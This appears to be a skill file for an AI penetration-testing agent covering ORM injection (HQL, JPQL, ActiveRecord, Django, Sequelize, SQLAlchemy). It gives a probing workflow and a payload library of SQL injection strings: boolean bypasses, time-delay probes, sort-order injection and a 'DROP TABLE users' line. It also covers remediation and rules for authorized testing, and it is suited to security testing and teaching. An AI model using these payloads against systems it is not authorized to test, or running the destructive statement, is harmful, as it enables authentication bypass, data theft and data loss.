---
skill: orm-injection
name: ORM Injection Testing
version: 1.0.0
category: injection
severity: high
owasp: [A03:2021]
cwe: [CWE-89, CWE-564]
tags: [vapt, injection, orm, hql, jpql, activerecord]
inputs: [target, endpoints, parameter]
outputs: [findings.json, poc/, evidence/]
---

# ORM Injection

## Purpose
Detect injection in queries constructed through or bypassing an ORM layer —
HQL, JPQL, ActiveRecord, Django `raw()`, SQLAlchemy `text()`, Sequelize
`literal()`, and ORM query-string concatenation.

## When to Use
- Endpoint filters/sorts/search backed by an ORM.
- Error messages mention `HQL`, `JPQL`, `QuerySyntaxException`,
  `ActiveRecord`, `SequelizeDatabaseError`, `Django` raw query.
- Any endpoint accepting `sort`, `order`, `filter`, `where`, `field` parameters.

## Preconditions & Signals
- Verbose ORM/database errors.
- Sort/order parameters reflected in query behaviour.
- Response differences between true/false predicates.

## Agent Workflow
1. **Map parameters** — identify `sort`, `order`, `filter`, `q`, `id`, `where`.
2. **Baseline** — record response for valid and invalid input.
3. **Syntax probe** — inject `'`, `"`, `(`, `)`, `--`; look for ORM errors.
4. **Boolean probe** — `' or '1'='1` / `' or 1=1 --`.
5. **Time-based probe** — `' or sleep(5) --` (MySQL), `' or pg_sleep(5) --`
   (Postgres), `'; waitfor delay '0:0:5' --` (MSSQL).
6. **HQL-specific probes** — see payload library.
7. **Confirm** — extract a canary value or observe deterministic time delay.
8. **Evidence** — request/response, timing delta, error text.

## Payload Library

**Generic SQL/ORM boolean**
```
' or '1'='1
' or 1=1 --
' or 'a'='a
```

**Hibernate HQL / JPA JPQL**
```
' or '1'='1
' or 1=1 --
%' or '1'='1
' or (select count(*) from User)>0 and '1'='1
' or function('sleep',5)=0 and '1'='1
```

**JPQL function-based time delay**
```
' or function('pg_sleep', 5) is null --
```

**ActiveRecord (Ruby) concatenation**
```
' OR 1=1 --
' OR (SELECT COUNT(*) FROM users) > 0 --
```

**Django `raw()` / `extra()`**
```
' OR 1=1 --
'; SELECT pg_sleep(5); --
```

**Sequelize `literal()` / `where` string**
```
' OR '1'='1
'; DROP TABLE users; --   # do not actually execute; use as syntax probe only
```

**SQLAlchemy `text()`**
```
' OR 1=1 --
' OR (SELECT 1 FROM pg_sleep(5)) IS NULL --
```

**Sort/order injection**
```
name, (CASE WHEN (1=1) THEN 1 ELSE 2 END)
name; SELECT pg_sleep(5) --
(select 1 from pg_sleep(5))
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| ORM-specific error (`QuerySyntaxException`, `SQLGrammarException`) | Injection point confirmed |
| Auth/filter bypass with boolean payload | Confirmed |
| Deterministic time delay | Blind confirmed |
| Extracted canary matches | Exploitation confirmed |

## False Positives
- WAF block response.
- Parameterized ORM usage (no concatenation) — payloads have no effect.
- Generic 500 with no ORM error detail.

## Tooling
`curl`, `Burp Suite`, `sqlmap --level 3 --dbms=<guess>`, `HQLMap`,
custom timing harness.

## Reporting
Endpoint, parameter, payload, error/timing evidence, impact (auth bypass,
data disclosure, potential RCE via DB functions).

## Remediation
- Use parameterized queries / named parameters in HQL, JPQL, SQLAlchemy,
  ActiveRecord (`where("name = ?", val)`).
- Whitelist `sort`/`order` fields against an allowlist.
- Never use `literal()`, `raw()`, `extra()`, or string interpolation with
  user input.
- Disable verbose ORM errors in production.

## Safety & Rules
- Authorized scope only.
- Use time-based confirmation instead of destructive statements.
- Never run `DROP`/`DELETE` — use syntax-only probes.
- Cap timing payloads at 5s and rate-limit.

## References
- OWASP: "SQL Injection Prevention Cheat Sheet" (ORM section)
- CWE-89 / CWE-564
- Hibernate / JPA query language docs